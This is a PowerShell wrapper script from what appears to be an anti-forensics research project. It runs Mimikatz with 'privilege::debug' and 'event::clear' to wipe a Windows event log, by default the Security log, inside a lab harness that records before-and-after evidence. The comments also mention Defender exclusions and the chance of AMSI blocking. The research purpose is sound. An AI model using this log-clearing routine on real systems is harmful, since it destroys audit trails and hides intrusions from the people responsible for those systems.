<#
.SYNOPSIS
    T-3, technique 4 of 4: Mimikatz `event::clear` (official gentilkiwi
    2.2.0/20220919, Win32 build -- see docs/DECISIONS.md D-007 and
    docs/TECHNIQUES.md for policy/sourcing/hash and the lab-confirmed
    1798-events-cleared result). Thin wrapper -- shared logic lives in
    Techniques-Common.ps1.

    Of the 4 techniques, this is the one MOST likely to be AMSI-flagged on
    its own (literal `mimikatz.exe` path + `event::clear` command string) --
    that is now isolated to this one file instead of taking the other 3
    techniques down with it.

.PARAMETER ScenarioId / RunId / TargetLog / MarkerCount / RepoRoot / OutputPath / SnapshotName
    Same meaning as the original Apply-Technique.ps1.

.NOTES
    STATUS: UNTESTED on real Windows via this wrapper -- the technique
    itself was already confirmed directly on the lab VM in P0-5
    (docs/TECHNIQUES.md, E-004, D-007). What's untested here is the wiring
    into the shared before/after/ledger run harness. Run the other three
    wrappers first; if this one gets AMSI-blocked, that is itself a valid,
    loggable result for the project (see docs/TECHNIQUES.md operational
    notes on AMSI) -- note it in EVIDENCE_LOG.md rather than just retrying
    blindly.

    VM-only, isolated network, institution policy already confirmed
    (D-007). Never run against a host with real data.
#>

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$ScenarioId,

    [Parameter(Mandatory = $true)]
    [string]$RunId,

    [string]$TargetLog = "Security",

    [int]$MarkerCount = 3,

    [string]$RepoRoot = "Z:\",

    [string]$OutputPath = "Z:\EVTX-Ledger",

    [string]$SnapshotName = "clean-baseline-with-shared-folder",

    [int]$DelaySeconds = 0,

    [switch]$ActivityLoad

)

$ErrorActionPreference = "Stop"
. (Join-Path $PSScriptRoot "Techniques-Common.ps1")

$action = {
    param($TargetLog, $RepoRoot)
    $mimikatzDir = Join-Path $RepoRoot "data\techniques\mimikatz\Win32"
    $mimikatzPath = Join-Path $mimikatzDir "mimikatz.exe"
    if (-not (Test-Path $mimikatzPath)) {
        throw "Cannot find mimikatz.exe at $mimikatzPath -- check -RepoRoot and docs/TECHNIQUES.md for setup (Defender exclusions etc.)"
    }
    # Mimikatz expects to find its own sibling files (mimidrv.sys, mimilib.dll,
    # etc.) relative to its current directory. Launching it with a full path
    # from a different working directory causes a native "parameter is
    # incorrect" failure (E-015) -- so cd into its own folder first, same as
    # the manual P0-5 test in docs/TECHNIQUES.md, then restore the original
    # location afterward regardless of outcome.
    Push-Location $mimikatzDir
    try {
        # Non-interactive: args run in order, then exit so it doesn't hang waiting for more input.
        $cmdArgs = "privilege::debug", "event::clear", "exit"
        & .\mimikatz.exe $cmdArgs
    }
    finally {
        Pop-Location
    }
}

Invoke-TechniqueRun -ScenarioId $ScenarioId -RunId $RunId -Technique "mimikatz_clear" `
    -TechniqueAction $action -TargetLog $TargetLog -MarkerCount $MarkerCount `
    -RepoRoot $RepoRoot -OutputPath $OutputPath -SnapshotName $SnapshotName -DelaySeconds $DelaySeconds -ActivityLoad:$ActivityLoad